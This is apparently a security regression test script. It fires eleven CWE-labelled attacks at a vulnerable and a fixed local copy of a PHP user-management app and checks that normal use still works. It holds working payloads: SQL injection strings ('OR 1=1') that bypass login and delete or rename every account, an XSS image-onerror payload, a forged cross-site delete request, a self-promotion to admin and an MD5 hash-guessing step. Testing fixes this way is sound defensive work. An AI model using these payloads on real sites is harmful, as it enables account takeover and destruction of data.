"""Attacks both versions of the app and writes down what happened.

    python attacks.py http://127.0.0.1:8001 http://127.0.0.1:8002

The first address is the vulnerable version, the second the fixed one. Both must
be your own copies on this computer: other addresses are refused. The database is
reset before every attack. Needs the mysql command and, for the browser attack,
playwright with Chrome.
"""
import argparse
import http.cookiejar
import json
import os
import pathlib
import re
import subprocess
import sys
import urllib.error
import urllib.parse
import urllib.request

HERE = pathlib.Path(__file__).resolve().parent
ADMIN = ("admin@example.test", "Correct-Horse-9")


def sql(text):
    env = dict(os.environ, MYSQL_PWD=os.environ.get("DB_PASS", ""))
    done = subprocess.run(["mysql", "-h", os.environ.get("DB_HOST", "127.0.0.1"), "-u", os.environ.get("DB_USER", "root"),
                           "-N", "-B", os.environ.get("DB_NAME", "casebook")],
                          input=text, env=env, capture_output=True, text=True, check=True)
    return done.stdout.strip()


def reset():
    sql((HERE / "schema.sql").read_text(encoding="utf-8"))


class Visitor:
    """One browser session without the browser."""

    def __init__(self, site):
        self.site, self.jar = site, http.cookiejar.CookieJar()
        self.web = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar))

    def ask(self, page, data=None, headers=None):
        body = urllib.parse.urlencode(data).encode() if data is not None else None
        try:
            with self.web.open(urllib.request.Request(f"{self.site}/{page}", body, headers or {}), timeout=15) as r:
                return r.status, r.read().decode("utf-8", "replace").strip()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace").strip()

    def token(self):
        found = re.search(r'name="csrf_token" value="(\w+)"', self.ask("login.php")[1])
        return {"csrf_token": found[1]} if found else {}

    def post(self, page, **data):
        """Like the real form: takes the token along if the page has one."""
        return self.ask(page, {**self.token(), **data})

    def login(self, email, password):
        return self.post("ajax.php?action=login", email=email, password=password)

    def who(self):
        return self.ask("index.php")[1]

    def session(self):
        return next((c.value for c in self.jar if c.name == "PHPSESSID"), None)


def admin(site):
    v = Visitor(site)
    v.login(*ADMIN)
    assert v.who().startswith("Signed in as Test Admin"), "the admin could not log in"
    return v


# Each attack returns (did it work, what was seen)

def login_without_password(site):
    v = Visitor(site)
    v.login("nobody' OR 1=1 -- ", "x")
    seen = v.who()
    return seen.startswith("Signed in as"), seen if seen.startswith("Signed in") else "still logged out"


def delete_everyone(site):
    admin(site).post("ajax.php?action=delete_user", id="2 OR 1=1")
    left = int(sql("SELECT COUNT(*) FROM users"))
    return left < 2, f"{left} of 3 accounts left"


def rename_everyone(site):
    admin(site).post("ajax.php?action=save_user", id="2 OR 1=1", fullname="Changed", contact="0")
    n = int(sql("SELECT COUNT(*) FROM users WHERE fullname='Changed'"))
    return n > 1, f"{n} of 3 accounts changed"


def make_myself_admin(site):
    v = Visitor(site)
    v.login("clerk@example.test", "Warehouse-Door-4")
    v.post("ajax.php?action=save_user", id="2", fullname="Test Clerk", email="clerk@example.test", contact="101", role="admin")
    role = sql("SELECT role FROM users WHERE id=2")
    return role == "admin", f"the clerk is now {role}"


def read_error_message(site):
    text = Visitor(site).login("'", "x")[1]
    leaks = [name for name, sign in [("SQL error", "SQL syntax"), ("file path", "admin_class.php"), ("line number", "on line")] if sign in text]
    return bool(leaks), "shows " + ", ".join(leaks) if leaks else f"shows “{text}”"


def forged_request(site):
    v = admin(site)
    # what another website can make the admin's browser send: the cookie, but no token
    code, _ = v.ask("ajax.php?action=delete_user", {"id": "3"}, {"Origin": "http://evil.example.test"})
    gone = sql("SELECT COUNT(*) FROM users WHERE id=3") == "0"
    return gone, f"answer {code}, account 3 {'deleted' if gone else 'still there'}"


def weak_password(site):
    v = Visitor(site)
    v.post("registration.php", fullname="New", email="new@example.test", password="123", confirm_password="123")
    made = sql("SELECT COUNT(*) FROM users WHERE email='new@example.test'") == "1"
    return made, "account made with password 123" if made else "refused"


def planted_session(site):
    v = Visitor(site)
    v.ask("login.php")
    before = v.session()
    v.login(*ADMIN)
    same = before is not None and before == v.session() and v.who().startswith("Signed in")
    return same, "same session number before and after login" if same else "new session number after login"


def crack_stored_passwords(site):
    import hashlib
    v = Visitor(site)
    v.login(*ADMIN)
    stored = sql("SELECT password FROM users WHERE id=1")
    guesses = ["password", "123456", "Correct-Horse-9"]
    hit = next((g for g in guesses if hashlib.md5(g.encode()).hexdigest() == stored), None)
    return hit is not None, "MD5, found with a word list" if hit else f"after one login: {stored[:7]}…, no longer MD5"


def login_page(site, email, answer=None):
    """Uses the real login page in Chrome. With answer, the server's reply is replaced."""
    from playwright.sync_api import sync_playwright
    with sync_playwright() as p:
        browser = p.chromium.launch(channel="chrome")
        page = browser.new_page()
        if answer:
            page.route("**/ajax.php*", lambda r: r.fulfill(status=200, content_type="text/html", body=answer))
        page.goto(f"{site}/login.php")
        page.wait_for_function("window.jQuery")
        page.fill("[name=email]", email)
        page.fill("[name=password]", "x")
        page.click("button")
        page.wait_for_selector(".alert")
        page.wait_for_timeout(500)
        ran, shown = page.evaluate("[window.ran === 1, document.querySelector('.alert').innerHTML]")
        browser.close()
    return ran, "the script ran" if ran else "it stayed text" if "&lt;img" in shown else "the message doesn't contain it"


SCRIPT = "<img src=x onerror=window.ran=1>"


def script_through_an_error(site):
    return login_page(site, "'" + SCRIPT)


def script_in_a_server_message(site):
    return login_page(site, "x", answer="Unknown user " + SCRIPT)


# Normal use has to keep working. These should succeed on both versions.

def right_password(site):
    return admin(site).who().startswith("Signed in"), ""


def wrong_password(site):
    v = Visitor(site)
    v.login(ADMIN[0], "wrong")
    return not v.who().startswith("Signed in"), ""


def edit_one(site):
    admin(site).post("ajax.php?action=save_user", id="2", fullname="O'Neil", email="clerk@example.test", contact="7")
    return sql("SELECT fullname FROM users ORDER BY id").split("\n") == ["Test Admin", "O'Neil", "Test Buyer"], ""


def delete_one(site):
    admin(site).post("ajax.php?action=delete_user", id="3")
    return sql("SELECT GROUP_CONCAT(id ORDER BY id) FROM users") == "1,2", ""


def register_then_login(site):
    v = Visitor(site)
    v.post("registration.php", fullname="New", email="new@example.test", password="Good-Pass-1", confirm_password="Good-Pass-1")
    v.login("new@example.test", "Good-Pass-1")
    return v.who().startswith("Signed in as New"), ""


ATTACKS = [
    ("Log in without a password", "CWE-89", login_without_password),
    ("Delete every account with one request", "CWE-89", delete_everyone),
    ("Change every account with one request", "CWE-89", rename_everyone),
    ("Clerk becomes admin", "CWE-915, CWE-862", make_myself_admin),
    ("Run a script through an error message", "CWE-79", script_through_an_error),
    ("Run a script if the server repeats input", "CWE-79", script_in_a_server_message),
    ("Another website deletes an account", "CWE-352", forged_request),
    ("Learn paths and SQL from an error", "CWE-209", read_error_message),
    ("Register with the password 123", "CWE-521", weak_password),
    ("Keep a session number through login", "CWE-384", planted_session),
    ("Guess stored passwords quickly", "CWE-916", crack_stored_passwords),
]
NORMAL = [
    ("Log in with the right password", right_password),
    ("Wrong password is refused", wrong_password),
    ("Edit one account, with an apostrophe in the name", edit_one),
    ("Delete one account", delete_one),
    ("Register, then log in", register_then_login),
]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("vulnerable")
    ap.add_argument("fixed")
    ap.add_argument("--json")
    a = ap.parse_args()
    sites = {"vulnerable": a.vulnerable.rstrip("/"), "fixed": a.fixed.rstrip("/")}
    for s in sites.values():
        if urllib.parse.urlparse(s).hostname not in ("127.0.0.1", "localhost", "::1"):
            sys.exit("Only for copies on your own computer.")
    out = {"attacks": [], "normal": []}
    for name, cwe, run in ATTACKS:
        row = {"attack": name, "weakness": cwe}
        for version, site in sites.items():
            reset()
            worked, seen = run(site)
            row[version] = {"worked": bool(worked), "seen": seen}
        out["attacks"].append(row)
        print(f"{name:<42}{'WORKS' if row['vulnerable']['worked'] else 'fails':<7}{row['vulnerable']['seen'][:48]:<50}"
              f"{'WORKS' if row['fixed']['worked'] else 'fails':<7}{row['fixed']['seen'][:60]}")
    print()
    for name, run in NORMAL:
        row = {"use": name}
        for version, site in sites.items():
            reset()
            row[version] = bool(run(site)[0])
        out["normal"].append(row)
        print(f"{name:<50}{'ok' if row['vulnerable'] else 'BROKEN':<9}{'ok' if row['fixed'] else 'BROKEN'}")
    if a.json:
        pathlib.Path(a.json).write_text(json.dumps(out, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
    bad = [r["attack"] for r in out["attacks"] if r["fixed"]["worked"]] + [r["use"] for r in out["normal"] if not r["fixed"]]
    not_shown = [r["attack"] for r in out["attacks"] if not r["vulnerable"]["worked"]]
    if not_shown:
        print("\nDid not work on the vulnerable version either:", ", ".join(not_shown))
    if bad:
        sys.exit("The fixed version fails: " + ", ".join(bad))


if __name__ == "__main__":
    main()
